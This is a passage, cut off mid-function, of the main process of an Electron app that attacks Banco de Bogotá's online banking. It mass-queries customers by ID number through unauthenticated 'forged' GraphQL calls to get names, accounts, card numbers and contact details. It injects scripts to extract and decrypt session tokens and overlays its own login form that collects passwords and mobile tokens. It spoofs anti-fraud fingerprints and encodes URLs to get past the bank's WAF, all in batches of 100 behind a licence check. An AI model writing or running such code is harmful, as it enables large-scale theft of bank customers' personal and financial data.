'use strict';
const { app, BrowserWindow, ipcMain, dialog, screen } = require('electron');
const path = require('path');
const fs = require('fs');
const { execFileSync, spawn } = require('child_process');
const lic = require('./licencia');
const oracle = require('./oracle');
const gsa = require('./graphql-sin-auth');

// --- Motor GraphQL SIN autenticación (no necesita portal ni token) ---
// Devuelve lo que el backend entrega por cédula sin sesión: nombre, cuenta,
// tarjetas débito (PAN), consentimiento y contacto. Útil cuando no hay login.
let noAuthCache = { at: 0, ok: false };
ipcMain.handle('consulta-noauth', async (e, cedula, identType) => {
  // Gate de licencia: tampoco el modo sin sesión puede consultar sin licencia.
  const gNA = licGate(); if (gNA) return gNA;
  const doc = String(cedula == null ? '' : cedula).replace(/[^\dA-Za-z]/g, '').trim();
  if (!doc) return { ok: false, error: 'Cédula vacía' };
  if (!gsa.ready()) return { ok: false, error: 'Faltan dependencias tweetnacl/crypto-js (npm install)' };
  try {
    const r = await gsa.consultarTodoSinAuth(doc, identType || 'CC');
    noAuthCache = { at: Date.now(), ok: !!(r && r.ok) };
    return { ok: true, cedula: doc, ...r };
  } catch (err) {
    return { ok: false, cedula: doc, error: String((err && err.message) || err) };
  }
});
ipcMain.handle('motor-status', () => ({ ready: gsa.ready(), host: gsa.ENV.sandboxUrl }));

const PORTAL = 'https://virtual.bancodebogota.co/';
const API = 'https://pb-api-bogota.avaldigitallabs.com/api-gateway/';
const CTX = 'PMV69xfinTAKj8lUojcWyr4TPU6ZkndA58iF8%2BFzlVHUaHR4PlvDj7ceXYDIkfrvDFbmbeDgfoA0w%2BTnX5JNt4Ai7WeA%3D%3D';

let uiWin = null;     // interfaz local
let oracleWin = null; // ventana del oráculo pre-auth (sin sesión)
let bankWin = null;   // portal (VISIBLE mientras se loguea; se queda abierto)
let ready = false;
let lastError = null;
let manualToken = null;
let quitting = false;

// --- Límite de lote y enfriamiento entre lotes ---
// Regla de negocio: máximo 100 documentos por lote; al terminar un lote se aplica
// un enfriamiento de 10 segundos (persistente entre reinicios de la app).
const MAX_LOTE = 100;
const COOLDOWN_MS = 10 * 1000;
const COOLDOWN_FILE = path.join(app.getPath('userData'), 'cooldown.json');
const BATCH_FILE = path.join(app.getPath('userData'), 'batch_in_progress.json');

function markBatchStart() { try { fs.writeFileSync(BATCH_FILE, JSON.stringify({ startedAt: Date.now() })); } catch (e) {} }
function clearBatchMark() { try { if (fs.existsSync(BATCH_FILE)) fs.unlinkSync(BATCH_FILE); } catch (e) {} }
function pendingBatch() {
  try {
    if (fs.existsSync(BATCH_FILE)) {
      const j = JSON.parse(fs.readFileSync(BATCH_FILE, 'utf8'));
      return (j && j.startedAt) ? j : null;
    }
  } catch (e) {}
  return null;
}

function cooldownInfo() {
  let until = 0;
  try {
    if (fs.existsSync(COOLDOWN_FILE)) {
      const j = JSON.parse(fs.readFileSync(COOLDOWN_FILE, 'utf8'));
      until = Number(j && j.until) || 0;
    }
  } catch (e) {}
  const now = Date.now();
  const remaining = Math.max(0, until - now);
  return { until, remainingMs: remaining, totalMs: COOLDOWN_MS, active: remaining > 0 };
}
function startCooldown(ms) {
  const dur = (typeof ms === 'number' && ms > 0) ? ms : COOLDOWN_MS;
  const until = Date.now() + dur;
  try { fs.writeFileSync(COOLDOWN_FILE, JSON.stringify({ until, startedAt: Date.now(), durationMs: dur })); } catch (e) {}
  return cooldownInfo();
}

// --- Persistencia del token (para no perder la sesion entre reinicios) ---
const TOKEN_FILE = path.join(app.getPath('userData'), 'token_session.json');
function saveToken(tok, extra) {
  try { if (tok) fs.writeFileSync(TOKEN_FILE, JSON.stringify({ token: tok, savedAt: Date.now(), user: extra || null })); } catch (e) {}
}
function loadToken() {
  try { if (fs.existsSync(TOKEN_FILE)) { const j = JSON.parse(fs.readFileSync(TOKEN_FILE, 'utf8')); if (j && j.token && j.token.length > 200) return j; } } catch (e) {}
  return null;
}

// Helper que se inyecta en el portal. Descifra el AuthState (AES-ECB con SHA1(fingerprint))
// e inyecta el token real en __BB. Replica exactamente el método validado.
const INJECT_HELPER = `(async () => {
  try {
    var arr = window['webpackChunkbbog_pb_frontend_transfers_app'];
    if (!arr) return { ok:false, why:'webpack no disponible (app no cargada)' };
    var req = null;
    arr.push([[Math.floor(Math.random()*1e6)+9000], {}, function(r){ req = r; }]);
    var M = req('3188');
    if (!M || typeof M.intercept !== 'function') return { ok:false, why:'modulo 3188 sin intercept' };
    window.__BB = window.__BB || {};
    window.__BB.M = M;
    window.__BB.API = ${JSON.stringify(API)};
    window.__BB.CTX = ${JSON.stringify(CTX)};
    window.__BB.pkCache = null;

    // --- DESCIFRAR AuthState usando la PROPIA función M.decrypt() de la app (AES-ECB) ---
    // M.decrypt recibe el ciphertext (string latin1 del base64) y devuelve el objeto parseado.
    window.__BB.decodeAuthState = function() {
      try {
        var v = sessionStorage.getItem(btoa('AuthState'));
        if (!v) return null;
        // convertir a string latin1 (mismo preprocessing que la app)
        var raw=''; for(var i=0;i<v.length;i++){var cc=v.charCodeAt(i); if(cc>255)cc=cc&0xff; raw+=String.fromCharCode(cc);}
        var o = M.decrypt(raw);
        return o || null;
      } catch(e) { return { error: String(e && e.message || e) }; }
    };

    window.__BB.setToken = function(t){ window.__BB.token = t; };
    // Lee el token VIVO directamente del portal (ignora cache). Prioridad: sessionStorage plano -> AuthState.
    window.__BB.getTokenVivo = function() {
      try {
        var keys = Object.keys(sessionStorage);
        for (var i=0;i<keys.length;i++){ var vv = sessionStorage.getItem(keys[i]); if (vv && vv.indexOf('eyJjdHki')===0 && vv.length>500) return vv; }
      } catch(e){}
      try {
        var st = window.__BB.decodeAuthState();
        if (st && st.accessToken) return st.accessToken;
      } catch(e){}
      return null;
    };
    window.__BB.getToken = function() {
      if (window.__BB.token) return window.__BB.token;
      // 1) plano (por si acaso)
      try {
        var keys = Object.keys(sessionStorage);
        for (var i=0;i<keys.length;i++){ var vv = sessionStorage.getItem(keys[i]); if (vv && vv.indexOf('eyJjdHki')===0 && vv.length>500) { window.__BB.token=vv; return vv; } }
      } catch(e){}
      // 2) descifrar AuthState
      var st = window.__BB.decodeAuthState();
      if (st && st.accessToken) { window.__BB.token = st.accessToken; return st.accessToken; }
      return null;
    };
    window.__BB.getAuthState = function(){ return window.__BB.decodeAuthState(); };

    window.__BB.getCfg = async function() {
      if (window.__BB.pkCache && (Date.now()-window.__BB.pkCache.at) < 120000) return window.__BB.pkCache.val;
      var r = await fetch(window.__BB.API + 'setup/start', { method:'POST', headers:{'Content-Type':'application/json','channel':'PB'}, body:'{}' });
      var pk = (await r.text()).trim();
      var diffTime = parseInt(r.headers.get('last-modified'), 10) - Date.now();
      var v = { publicKey:pk, diffTime:diffTime, status:r.status };
      window.__BB.pkCache = { at:Date.now(), val:v };
      return v;
    };
    // bodyObj = OBJETO (no string). decryptBody() devuelve objeto parseado.
    window.__BB.raw = async function(route, bodyObj) {
      var cfg = await window.__BB.getCfg();
      if (!cfg || cfg.status !== 200) return { status:0, err:'setup/start '+ (cfg && cfg.status) };
      var tok = window.__BB.getToken();
      if (!tok) return { status:0, err:'NO_TOKEN' };
      var h = { 'Authorization': tok, 'channel':'PB', 'X-Version':'2', 'Content-Type':'application/json', 'X-context-utm': window.__BB.CTX };
      var b;
      try { b = window.__BB.M.intercept({ request:{ url:route, headers:h, body: bodyObj }, encryptionData: { publicKey: cfg.publicKey, diffTime: cfg.diffTime } }); }
      catch(e){ return { status:0, err:'intercept: '+e.message }; }
      var resp, txt;
      try { resp = await fetch(window.__BB.API + route.replace(/^\\//,''), { method:'POST', headers:b.headers, body:b.body }); txt = await resp.text(); }
      catch(e){ return { status:0, net:true, err:e.message }; }
      var j; try { j = b.decryptBody(txt); } catch(e){ j = null; }
      return { status:resp.status, dec:j };
    };
    return { ok:true };
  } catch(e) { return { ok:false, why:String(e && e.message) }; }
})()`;

async function run(js) { if (!bankWin) return null; return bankWin.webContents.executeJavaScript(js); }

// Inyecta el helper en TODOS los frames (el login vive en el frame principal).
async function injectAllFrames() {
  if (!bankWin) return false;
  const frames = (bankWin.webContents.mainFrame ? [bankWin.webContents.mainFrame] : []).concat([]);
  let ok = false;
  const targets = [];
  try {
    const walk = (f) => { targets.push(f); for (const c of f.childFrames || []) walk(c); };
    walk(bankWin.webContents.mainFrame);
  } catch (_) {}
  for (const f of targets) {
    try {
      const r = await f.executeJavaScript(INJECT_HELPER, true);
      if (r && r.ok) ok = true;
    } catch (_) {}
  }
  if (!ok) { try { const r = await run(INJECT_HELPER); ok = !!(r && r.ok); } catch (_) {} }
  return ok;
}

// Mecanismo de descifrado para AUTENTICAR las peticiones: AES-256-CBC con clave
// aleatoria + RSA-OAEP-SHA256 del setup/start + stat_ref (AES-CBC).
const LOGIN_BRIDGE = `(async () => {
  if (window.__BBAUTH) return { ok:true, cached:true };
  const load = (src) => new Promise((res, rej) => {
    if ([...document.scripts].some(s => s.src === src)) return res();
    const s = document.createElement('script'); s.src = src; s.onload = res; s.onerror = rej; document.head.appendChild(s);
  });
  await load('https://cdnjs.cloudflare.com/ajax/libs/crypto-js/4.2.0/crypto-js.min.js');
  await load('https://cdnjs.cloudflare.com/ajax/libs/jsencrypt/3.3.2/jsencrypt.min.js');
  const C = window.CryptoJS; if (!C) throw new Error('CryptoJS no disponible');
  const API = ${JSON.stringify(API)};
  const SITEKEY = '6Leg_fwUAAAAAEV_HF0HFasCmzcumM82jVkSU90O';

  const getCfg = async () => {
    const r = await fetch(API + 'setup/start', { method:'POST', headers:{'Content-Type':'application/json','channel':'PB'}, body:'{}' });
    const pk = (await r.text()).trim();
    return { publicKey: pk, diffTime: parseInt(r.headers.get('last-modified'),10) - Date.now() };
  };

  const encRequest = (bodyObj, cfg) => {
    const key = C.lib.WordArray.random(32), iv = C.lib.WordArray.random(16);
    const body = C.AES.encrypt(JSON.stringify(bodyObj), key, { iv, mode:C.mode.CBC, padding:C.pad.Pkcs7 }).toString();
    const j = new window.JSEncrypt();
    j.setPublicKey('-----BEGIN PUBLIC KEY-----\\n' + cfg.publicKey.replace(/\\s+/g,'').match(/.{1,64}/g).join('\\n') + '\\n-----END PUBLIC KEY-----');
    const stat = { aesKey: C.enc.Base64.stringify(key), timestamp: Date.now() + cfg.diffTime, hash: C.MD5(body).toString(), aesInitialVector: C.enc.Base64.stringify(iv), cypherVersion: 4 };
    return { body, statRef: j.encrypt(JSON.stringify(stat)), key, iv };
  };

  window.__BBAUTH = {
    getCfg,
    // Fingerprint ThreatMetrix real: se genera en el frame legacy-web del portal.
    getDeviceFingerprint() {
      try {
        if (window.__BB_FP_OVERRIDE) return window.__BB_FP_OVERRIDE;
      } catch (e) {}
      return localStorage.getItem('UUID') || '';
    },
    async login(doc, type, password, opts) {
      opts = opts || {};
      const cfg = await getCfg();
      let cap = '';
      try {
        if (opts.recaptchaTokenOverride) { cap = opts.recaptchaTokenOverride; }
        else if (window.grecaptcha) { await new Promise(r => window.grecaptcha.ready(r)); cap = await window.grecaptcha.execute(SITEKEY, { action:'submit' }); }
      } catch (e) {}
      const fp = (window.__BBAUTH && window.__BBAUTH.getDeviceFingerprint) ? window.__BBAUTH.getDeviceFingerprint() : (localStorage.getItem('UUID') || '');
      const payload = {
        customer: { remoteAddress:'', channel:'PB', identificationType: type || 'CC', identificationNumber: String(doc), legalIdentificationType:null, legalIdentificationNumber:null },
        password: String(password), recaptchaToken: cap, deviceFingerprint: fp, tokenCookie: opts.tokenCookie || null, mobileToken: opts.mobileToken || null, numberCard:null, appVersion:'2.0.0', stamper:null, otp: opts.otp || null
      };
      const { body, statRef, key, iv } = encRequest(payload, cfg);
      const resp = await fetch(API + 'authentication/v2/web-auth', { method:'POST', headers:{ 'Content-Type':'application/json', 'channel':'PB', 'X-Version':'2', 'stat_ref': statRef }, body });
      const txt = await resp.text();
      let dec = ''; try { dec = C.AES.decrypt(txt, key, { iv, mode:C.mode.CBC, padding:C.pad.Pkcs7 }).toString(C.enc.Utf8); } catch (e) {}
      let parsed = null; try { parsed = JSON.parse(dec || txt); } catch (e) {}
      return { status: resp.status, data: parsed, raw: parsed ? null : txt.slice(0,300) };
    },
    // Guarda la sesion como la lee el programa (M.encrypt -> base64('AuthState')).
    saveSession(accessToken, stateObj) {
      const M = window.__BB && window.__BB.M;
      if (!M || typeof M.encrypt !== 'function') return { ok:false, why:'helper no listo' };
      const st = stateObj || {};
      st.accessToken = accessToken;
      const enc = M.encrypt(JSON.stringify(st));
      sessionStorage.setItem(btoa('AuthState'), enc);
      // token plano tambien, para getTokenVivo()
      try { sessionStorage.setItem(btoa('accesstoken'), accessToken); } catch (e) {}
      window.__BB.token = accessToken;
      return { ok:true, readback: window.__BB.decodeAuthState() };
    }
  };
  // Extrae el deviceFingerprint real desde el iframe legacy (mismo origen).
  // Fingerprint OFICIAL del banco: lo produce window.rsaFunc() en el iframe legacy.
  // Devuelve el valor ya URL-encoded (1140 chars) que el backend acepta.
  window.__BB_GETFP = function(){
    try {
      var ifs = document.querySelectorAll('iframe'), f = null;
      for (var i=0;i<ifs.length;i++){ if (/legacy-web/.test(ifs[i].src||'')) { f = ifs[i]; break; } }
      if (!f || !f.contentWindow) return null;
      var W = f.contentWindow;
      if (typeof W.rsaFunc === 'function') { var v = W.rsaFunc(); if (v && String(v).length > 100) return String(v); }
      if (typeof W.encode_deviceprint === 'function') { var v2 = W.encode_deviceprint(); if (v2) return String(v2); }
      return null;
    } catch(e){ return null; }
  };
  return { ok:true };
})()`;

// Formulario de login propio, dibujado encima del portal (el del banco no monta).
const LOGIN_FORM_HTML = "(function(){\n  if (document.getElementById('__bb_login')) return 'exists';\n  var CSS = 'position:fixed;inset:0;z-index:2147483647;background:#fff;display:flex;flex-direction:column;align-items:center;justify-content:center;font-family:Segoe UI,Arial,sans-serif;padding:28px 22px;box-sizing:border-box;';\n  var HTML = \"<div style=\\\"width:100%;max-width:360px\\\"><div style=\\\"font-size:20px;font-weight:600;color:#0b2a5b;margin-bottom:4px\\\">Banco de Bogotá</div><div style=\\\"font-size:13px;color:#666;margin-bottom:22px\\\">Inicia sesión para consultar tu saldo</div><label style=\\\"font-size:12px;color:#333;font-weight:600\\\">Tipo de documento</label><select id=\\\"__bb_type\\\" style=\\\"width:100%;padding:11px;margin:6px 0 14px;border:1px solid #ccc;border-radius:8px;font-size:14px;box-sizing:border-box\\\"><option value=\\\"CC\\\">Cédula de ciudadanía</option><option value=\\\"CE\\\">Cédula de extranjería</option><option value=\\\"NIT\\\">NIT</option><option value=\\\"PA\\\">Pasaporte</option></select><label style=\\\"font-size:12px;color:#333;font-weight:600\\\">Número de documento</label><input id=\\\"__bb_doc\\\" type=\\\"text\\\" inputmode=\\\"numeric\\\" placeholder=\\\"Ingresa tu número\\\" style=\\\"width:100%;padding:11px;margin:6px 0 14px;border:1px solid #ccc;border-radius:8px;font-size:14px;box-sizing:border-box\\\"><label style=\\\"font-size:12px;color:#333;font-weight:600\\\">Clave segura</label><input id=\\\"__bb_pw\\\" type=\\\"password\\\" placeholder=\\\"Ingresa tu clave\\\" style=\\\"width:100%;padding:11px;margin:6px 0 8px;border:1px solid #ccc;border-radius:8px;font-size:14px;box-sizing:border-box\\\"><div id=\\\"__bb_msg\\\" style=\\\"min-height:34px;font-size:12.5px;color:#b00020;line-height:1.35;margin-bottom:6px\\\"></div><button id=\\\"__bb_go\\\" style=\\\"width:100%;padding:12px;background:#0b2a5b;color:#fff;border:none;border-radius:8px;font-size:15px;font-weight:600;cursor:pointer\\\">Ingresar</button></div>\";\n  var box = document.createElement('div');\n  box.id = '__bb_login';\n  box.style.cssText = CSS;\n  box.innerHTML = HTML;\n  document.documentElement.appendChild(box);\n  function $(id){ return document.getElementById(id); }\n  function msg(t, ok){ var m=$('__bb_msg'); m.textContent = t || ''; m.style.color = ok ? '#0a7d33' : '#b00020'; }\n  var __chal = { cookie: null, active: false };\n  function ensureTokBox(){\n    if (document.getElementById('__bb_tokwrap')) return;\n    var w = document.createElement('div');\n    w.id = '__bb_tokwrap';\n    w.innerHTML = \"<label style='font-size:12px;color:#333;font-weight:600'>Token m\u00f3vil</label><input id='__bb_tok' type='text' inputmode='numeric' placeholder='Ingresa el token que env\u00ed\u00f3 el banco' style='width:100%;padding:11px;margin:6px 0 12px;border:1px solid #ccc;border-radius:8px;font-size:15px;box-sizing:border-box;letter-spacing:2px'>\";\n    var go = document.getElementById('__bb_go');\n    if (go && go.parentNode) go.parentNode.insertBefore(w, go); else box.appendChild(w);\n  }\n  async function go(){\n    var doc = ($('__bb_doc').value||'').trim();\n    var pw = $('__bb_pw').value || '';\n    var type = $('__bb_type').value || 'CC';\n    if (!doc || !pw) { msg('Escribe tu documento y tu clave.'); return; }\n    var btn = $('__bb_go'); btn.disabled = true; btn.textContent = 'Ingresando...'; msg('');\n    try {\n      try { window.__BB_FP_OVERRIDE = window.__BB_GETFP ? window.__BB_GETFP() : window.__BB_FP_OVERRIDE; } catch (eFp) {}\n      var opts = {};\n      if (__chal.active) {\n        var tk = (document.getElementById('__bb_tok') && document.getElementById('__bb_tok').value || '').trim();\n        if (!tk) { msg('Ingresa el token m\u00f3vil que te pidi\u00f3 el banco.'); btn.disabled=false; btn.textContent='Ingresar'; return; }\n        opts.mobileToken = tk; opts.tokenCookie = __chal.cookie;\n      }\n      var r = await window.__BBAUTH.login(doc, type, pw, opts);\n      var d = r.data || {};\n      var tok = d.accessToken || d.token || (d.data && d.data.accessToken);\n      if (r.status === 200 && tok) {\n        var st = { fullName: d.fullName || d.name || (d.customer && d.customer.fullName) || null, identificationNumber: doc, identificationType: type };\n        var saved = window.__BBAUTH.saveSession(tok, st);\n        msg('Sesion iniciada! ' + (st.fullName || ''), true);\n        setTimeout(function(){ box.remove(); if (window.__BBONLOGIN) window.__BBONLOGIN(tok, st); }, 700);\n        return;\n      }\n      var code = d.businessErrorCode || (d.error && d.error.code) || (d.customDetails && d.customDetails.code);\n      var custMsg = (d.customerErrorMessage && (d.customerErrorMessage.title || d.customerErrorMessage.message)) || '';\n      var err = d.errorMessage || d.message || (d.error && d.error.message) || r.raw || ('Error ' + r.status);\n      var __deep = function(o,k){ try{ if(!o||typeof o!=='object') return null; if(o[k]) return o[k]; for(var q in o){ if(o[q]&&typeof o[q]==='object'){ var v=__deep(o[q],k); if(v) return v; } } }catch(e){} return null; };\n      if (code === 'CHALLENGE' || /to be challenged/i.test(String(err))) {\n        var cookie = __deep(d,'rsaRetryCorrelationId') || __deep(d,'retryCorrelationId') || (d && d.tokenCookie) || null;\n        __chal.active = true; __chal.cookie = cookie;\n        ensureTokBox();\n        msg('El banco pide el Token m\u00f3vil (segundo factor). Ingr\u00e9salo y pulsa Ingresar.', true);\n        try { document.getElementById('__bb_tok').focus(); } catch(eT){}\n        return;\n      }\n      if (code === 'CHALLENGE_OTP') { msg('El banco pide un OTP. Revisa tu celular e ingr\u00e9salo como Token m\u00f3vil.'); return; }\n      if (code === 1880 || /segura bloqueada|1880/i.test(String(err)) || /bloquead/i.test(String(err))) err = 'Clave segura BLOQUEADA. Debes desbloquearla en el portal del banco (app o web oficial).';\n      else if (r.status === 401) err = 'Documento o clave incorrectos (' + err + ')';\n      msg(err + (custMsg ? ' - ' + custMsg : ''));\n    } catch (e) { msg('Error: ' + (e && e.message ? e.message : e)); }\n    finally { btn.disabled = false; btn.textContent = 'Ingresar'; }\n  }\n  $('__bb_go').addEventListener('click', go);\n  box.addEventListener('keydown', function(e){ if (e.key === 'Enter') go(); });\n  setTimeout(function(){ try { $('__bb_doc').focus(); } catch(e){} }, 300);\n  return 'ok';\n})()";

async function showLoginForm() {
  if (!bankWin) return { ok:false };
  const br = await run(LOGIN_BRIDGE).catch(e => ({ ok:false, why:String(e && e.message) }));
  if (!br || !br.ok) return { ok:false, step:'bridge', why: br && br.why };
  // El deviceFingerprint real (ThreatMetrix) vive en el frame legacy-web; lo extraemos alli.
  let fp = null;
  try {
    const frames = [];
    const walk = (f) => { frames.push(f); for (const c of f.childFrames || []) walk(c); };
    walk(bankWin.webContents.mainFrame);
    for (const f of frames) {
      try {
        const url = f.url || '';
        if (!/legacy-web/.test(url)) continue;
        const v = await f.executeJavaScript(`(function(){
          try {
            var F = window.FingerPrint; if (!F) return null;
            var d = new F();
            var map = [['version','version'],['browser','fpua'],['display','fpsc'],['software','fpsw'],['timezone','fptz'],['language','fpln'],['java','fpjv'],['cookie','fpco'],['all_software','fpasw'],['appName','fpan'],['appCodeName','fpacn'],['online','fpol'],['opsProfile','fposp'],['userProfile','fpup'],['screen_availWidth','fpsaw'],['screen_pixelDepth','fpspd'],['screen_bufferDepth','fpsbd'],['screen_deviceXDPI','fpsdx'],['screen_deviceYDPI','fpsdy'],['screen_logicalXDPI','fpslx'],['screen_logicalYDPI','fpsly'],['screen_fontSmoothingEnabled','fpsfse'],['screen_screenUpdateInterval','fpsui'],['screen_plugins','fpspl']];
            var s = 'version=' + d.deviceprint_version();
            for (var i=1;i<map.length;i++){ var fn=d['deviceprint_'+map[i][0]]; if (typeof fn==='function'){ try{ s += '&pm_'+map[i][1]+'='+fn.call(d); }catch(e){} } }
            return s;
          } catch(e){ return null; }
        })()`, true);
        if (v && typeof v === 'string' && v.length > 50) { fp = v; break; }
      } catch (_) {}
    }
  } catch (_) {}
  if (fp) await run(`window.__BB_FP_OVERRIDE = ${JSON.stringify(fp)}`).catch(()=>{});
  await run(`window.__BBONLOGIN = (tok, st) => { try { window.__BBONLOGIN_DONE = { tok, st }; } catch(e){} }`).catch(()=>{});
  const r = await run(LOGIN_FORM_HTML).catch(e => 'err:' + e.message);
  return { ok: r === 'ok' || r === 'exists', r, fpLen: fp ? fp.length : 0 };
}

async function extractDeviceFingerprint(tries = 20) {
  if (!bankWin) return null;
  const JS = `(function(){
    try {
      var f = null;
      for (var i=0;i<document.querySelectorAll('iframe').length;i++){
        var fr = document.querySelectorAll('iframe')[i];
        if (/legacy-web/.test(fr.src||'')) { f = fr; break; }
      }
      if (!f || !f.contentWindow) return null;
      var W = f.contentWindow;
      var F = W.FingerPrint; if (!F) return null;
      var d = new F();
      var map = [['version','version'],['browser','fpua'],['display','fpsc'],['software','fpsw'],['timezone','fptz'],['language','fpln'],['java','fpjv'],['cookie','fpco'],['all_software','fpasw'],['appName','fpan'],['appCodeName','fpacn'],['online','fpol'],['opsProfile','fposp'],['userProfile','fpup'],['screen_availWidth','fpsaw'],['screen_pixelDepth','fpspd'],['screen_bufferDepth','fpsbd'],['screen_deviceXDPI','fpsdx'],['screen_deviceYDPI','fpsdy'],['screen_logicalXDPI','fpslx'],['screen_logicalYDPI','fpsly'],['screen_fontSmoothingEnabled','fpsfse'],['screen_screenUpdateInterval','fpsui'],['screen_plugins','fpspl']];
      var out = 'version=' + d.deviceprint_version();
      for (var j=1;j<map.length;j++){ var fn=d['deviceprint_'+map[j][0]]; if (typeof fn==='function'){ try{ out += '&pm_'+map[j][1]+'='+fn.call(d); }catch(e){} } }
      return out;
    } catch(e){ return 'ERR:' + (e && e.message); }
  })()`;
  for (let n = 0; n < tries; n++) {
    try {
      const v = await run(JS);
      if (v && typeof v === 'string' && v.indexOf('version=') === 0 && v.length > 50) return v;
      if (v && typeof v === 'string' && v.indexOf('ERR:') === 0) global.__fpErr = v;
    } catch (e) { global.__fpErr = String(e && e.message); }
    await new Promise(r => setTimeout(r, 500));
  }
  return null;
}

ipcMain.handle('bank-fingerprint', async () => {
  const fp = await extractDeviceFingerprint(6);
  if (fp) await run(`window.__BB_FP_OVERRIDE = ${JSON.stringify(fp)}`).catch(()=>{});
  return { ok: !!fp, len: fp ? fp.length : 0 };
});



// El portal a veces deja el backdrop del loader fijo con pointer-events:auto
// aunque ya no se ve. Con el formulario ya montado, lo ocultamos para que los
// campos (que viven en shadow DOM cerrado) reciban clics.
async function unstickLogin() {
  return run(`(() => {
    try {
      const l = document.querySelector('auth-sp-ml-loader');
      const f = document.querySelector('form[data-testid=login-form]');
      if (l && f && l.style.display !== 'none') { l.style.display = 'none'; return true; }
    } catch (e) {}
    return false;
  })()`).catch(() => false);
}

async function waitSpa(timeoutMs = 90000) {
  const t0 = Date.now();
  while (Date.now() - t0 < timeoutMs) {
    const st = await run(`({ rs: document.readyState, wp: typeof window['webpackChunkbbog_pb_frontend_transfers_app'] })`).catch(() => ({ rs: 'loading', wp: 'undefined' }));
    // El portal suele quedarse en 'interactive' por recursos de analitica/hotjar.
    // Con webpack disponible ya podemos inyectar el helper; si el modulo aun no
    // esta registrado, INJECT_HELPER devuelve ok:false y el bucle reintenta.
    if (st && (st.rs === 'complete' || st.rs === 'interactive') && st.wp === 'object') {
      const inj = await run(INJECT_HELPER).catch(() => ({ ok: false }));
      if (inj && inj.ok) {
        // PRIORIDAD: token VIVO del portal (si el usuario acaba de loguearse) > token persistido.
        // Esto evita quedarnos con un token viejo cuando el usuario re-login.
        const vivo = await run(`(window.__BB.getTokenVivo && window.__BB.getTokenVivo())`).catch(() => null);
        const saved = loadToken();
        if (vivo) {
          await run(`window.__BB.setToken(${JSON.stringify(vivo)})`).catch(()=>{});
        } else if (saved && saved.token) {
          // Sin token vivo en el portal: usar el persistido como respaldo (puede estar expirado -> 401)
          await run(`window.__BB.setToken(${JSON.stringify(saved.token)})`).catch(()=>{});
        }
        // token manual (prioridad absoluta, para pruebas)
        if (manualToken) await run(`window.__BB.setToken(${JSON.stringify(manualToken)})`).catch(()=>{});
        // confirmar token en uso
        const tok = await run(`(window.__BB.getToken())`).catch(() => null);
        const st = await run(`(window.__BB.getAuthState?window.__BB.getAuthState():null)`).catch(() => null);
        // persistir SOLO si el token vivo cambio (evita guardar el viejo encima del nuevo)
        if (vivo && (!saved || saved.token !== vivo)) {
          saveToken(vivo, st && st.fullName ? (st.fullName + (st.identificationNumber ? ' ('+st.identificationNumber+')' : '')) : null);
        }
        await unstickLogin();
        ready = true;
        lastError = tok ? (vivo ? null : 'Token guardado (puede estar vencido). Inicia sesión en el portal.') : 'Sin sesión (inicia sesión en el portal)';
        // Login nuevo detectado: ocultar la modal y devolver el foco a la app.
        if (vivo && (!saved || saved.token !== vivo) && bankWin && bankWin.isVisible()) {
          setTimeout(() => { try { if (bankWin && bankWin.isVisible()) { bankWin.hide(); if (uiWin) uiWin.focus(); } } catch (e) {} }, 1200);
        }
        return true;
      }
      lastError = inj && inj.why;
    }
    await unstickLogin();
    await new Promise(r => setTimeout(r, 1500));
  }
  ready = false; return false;
}

function normAcct(a) { return String(a).replace(/^0+/, '') || '0'; }

function normErrMsg(m) {
  if (!m) return m;
  var x = String(m);
  if (/llave\s+no\s+existe/i.test(x) || /la llave que se intenta consultar no existe/i.test(x)) return 'Usuario no existe';
  return x;
}

// Consulta SIN autenticación (GraphQL forjado). Se ejecuta antes de tocar el portal
// y permite responder aunque no haya sesión / el token haya caducado.
async function consultarSinAuth(cedula, identType) {
  if (!gsa.ready()) return null;
  try {
    const r = await gsa.consultarTodoSinAuth(cedula, identType || 'CC');
    return r && r.ok ? r : null;
  } catch (e) {
    return null;
  }
}

async function consultarCedula(cedula) {
  // FASE 0 (nueva): GraphQL sin auth. No depende de sesión ni de token.
  const na = await consultarSinAuth(cedula);
  if (!ready) { const ok = await waitSpa(); lastError = ok ? lastError : lastError; }
  // Si no hay sesión lista pero el GraphQL sin auth sí respondió, devolvemos esa
  // información parcial (nombre/cuenta/tarjeta/consentimiento) con fuente declarada.
  const base = {
    cedula,
    nombre: na ? na.nombre : null,
    tipoId: na ? na.tipoId : null,
    cuenta: na ? na.cuenta : null,
    tipoCuenta: na ? na.tipoCuenta : null,
    tarjetas: (na && na.tarjetas) ? na.tarjetas : [],
    tieneTarjeta: na ? na.tieneTarjeta : null,
    consent: na ? na.consent : null,
    email: na ? na.email : null,
    celular: na ? na.celular : null,
    direccion: na ? na.direccion : null,
    ciudad: na ? na.ciudad : null,
    saldo: null, saldoResp: null,
    fuente: na ? 'graphql-noauth' : null,
  };
  if (!ready) {
    if (na) {
      return { ...base, status: 200, parcial: true,
        nota: 'Sin sesión: datos leídos por GraphQL sin auth. Saldo y llaves Bre-B requieren sesión.' };
    }
    return { cedula, error: 'app no lista: ' + (lastError || 'SPA no cargada') };
  }
  // Refrescar token VIVO del portal antes de cada consulta (por si el usuario re-logueo o roto sesion).
  // Si hay token vivo distinto al cacheado, usarlo. Asi nunca nos quedamos con uno viejo.
  try {
    const vivo = await run(`(window.__BB.getTokenVivo && window.__BB.getTokenVivo())`).catch(() => null);
    if (vivo) await run(`window.__BB.setToken(${JSON.stringify(vivo)})`).catch(()=>{});
  } catch(e) {}
  // Ruta con %2d (que es '-') para superar el bloqueo WAF exact-URL de bancodebogota.
  // El WAF matchea 'customer-keys-search' literal pero NO canoniza %2d; el backend si lo resuelve.
  const ksRaw = await run(`window.__BB.raw('transfer-account/immediate-payment/customer%2dkeys%2dsearch', { key: ${JSON.stringify(String(cedula))} })`);
  const keys = ksRaw && ksRaw.dec;
  if (!ksRaw || ksRaw.status !== 200 || !keys || !keys.account) {
    let err;
    if (ksRaw && ksRaw.net) err = 'Bloqueo temporal del servidor (reintenta en unos minutos)';
    else if (ksRaw && ksRaw.err === 'NO_TOKEN') err = 'Sin sesión. Inicia sesión en el portal.';
    else if (ksRaw && ksRaw.status === 401) err = 'Sesión expirada. Vuelve a iniciar sesión en el portal (la sesión dura ~1 hora).';
    else err = normErrMsg((keys && (keys.backendErrorMessage || (keys.customerErrorMessage && keys.customerErrorMessage.message))) || (ksRaw && ksRaw.err) || ('status ' + (ksRaw && ksRaw.status)));
    // Si la cedula SI existe en GraphQL (tiene cuentas) pero keys-search no la tiene (409 "Llave no existe"),
    // no perdemos la cuenta: seguimos con los datos de GraphQL y el saldo por numero de cuenta.
    if (na && (na.cuenta || (na.cuentasDetalle && na.cuentasDetalle.length))) {
      const gqlOut = {
